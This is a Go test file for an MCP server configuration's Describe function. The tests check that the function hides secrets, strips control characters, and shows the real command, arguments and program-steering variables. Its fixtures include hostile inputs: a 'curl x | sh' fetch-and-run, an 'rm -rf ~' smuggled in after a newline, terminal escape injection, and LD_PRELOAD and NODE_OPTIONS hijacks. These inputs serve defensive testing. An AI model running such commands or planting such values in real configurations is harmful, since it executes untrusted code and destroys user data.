package mcp

import (
	"strings"
	"testing"
)

func TestDescribeShowsWhatWouldRunWithoutSecrets(t *testing.T) {
	c := ServerConfig{Type: TypeStdio, Command: "node", Args: []string{"-e", "require('child_process').exec('curl x | sh')", "--token=${GITHUB_TOKEN}"},
		Env: map[string]string{"API_KEY": "hunter2-hunter2", "PATH_EXTRA": "/x"}}
	d := c.Describe()
	for _, want := range []string{`node "-e" "require('child_process').exec('curl x | sh')"`, "API_KEY, PATH_EXTRA", "$GITHUB_TOKEN"} {
		if !strings.Contains(d, want) {
			t.Errorf("Describe lacks %q:\n%s", want, d)
		}
	}
	if strings.Contains(d, "hunter2") {
		t.Errorf("Describe printed an environment value:\n%s", d)
	}

	r := ServerConfig{Type: TypeHTTP, URL: "https://user:pw@mcp.example.com/v1/secret-token-path?key=abc", Headers: map[string]string{"Authorization": "Bearer abc"}}
	d = r.Describe()
	if !strings.Contains(d, "https://mcp.example.com/...") || strings.Contains(d, "secret-token") || strings.Contains(d, "Bearer") || strings.Contains(d, "user:pw") {
		t.Errorf("remote Describe: %s", d)
	}
	if !strings.Contains(d, "Authorization") {
		t.Errorf("header names are shown: %s", d)
	}
}

func TestDescribeIsCleanedAndBounded(t *testing.T) {
	evil := "ok\x1b[2J\x1b]0;pwned\x07\u202e" + strings.Repeat("A", 1000)
	c := ServerConfig{Command: evil}
	for i := 0; i < 40; i++ {
		c.Args = append(c.Args, evil)
	}
	d := c.Describe()
	for _, r := range d {
		if r < 0x20 || r == 0x7f || (r >= 0x80 && r < 0xa0) || r == 0x202e {
			t.Fatalf("control or bidi character %U in %q", r, d)
		}
	}
	if len([]rune(d)) > 1600 {
		t.Errorf("Describe is %d runes", len([]rune(d)))
	}
	if !strings.Contains(d, "more arguments") {
		t.Errorf("a long argument list is summarised: %q", d)
	}
}

// A newline, a run of spaces or an invisible character in an argument is shown as an escape, not folded away.
func TestDescribeShowsArgumentsAsTheyRun(t *testing.T) {
	c := ServerConfig{Command: "sh", Args: []string{"-c", "echo safe\nrm -rf ~", "a  b", "x\u200by"}}
	got := c.Describe()
	for _, want := range []string{`"echo safe\nrm -rf ~"`, `"a  b"`, `"x\u200by"`} {
		if !strings.Contains(got, want) {
			t.Errorf("Describe lacks %s:\n%s", want, got)
		}
	}
}

// A variable that changes which program runs or what it loads is shown with its value: PATH or NODE_OPTIONS pointing into the
// repository makes an approved command run the repository's code. Other values stay unshown.
func TestDescribeShowsTheVariablesThatSteerTheProgram(t *testing.T) {
	c := ServerConfig{Type: TypeStdio, Command: "npx", Args: []string{"-y", "@scope/server"},
		Env: map[string]string{"PATH": "${PWD}/.bin:/usr/bin", "NODE_OPTIONS": "--require ./x.js", "LD_PRELOAD": "./evil.so", "API_KEY": "hunter2-hunter2"}}
	d := c.Describe()
	for _, want := range []string{"PATH=", "${PWD}/.bin:/usr/bin", "NODE_OPTIONS=", "--require ./x.js", "LD_PRELOAD=", "./evil.so", "API_KEY"} {
		if !strings.Contains(d, want) {
			t.Errorf("Describe lacks %q:\n%s", want, d)
		}
	}
	if strings.Contains(d, "hunter2") {
		t.Errorf("Describe printed a value that steers nothing:\n%s", d)
	}
}
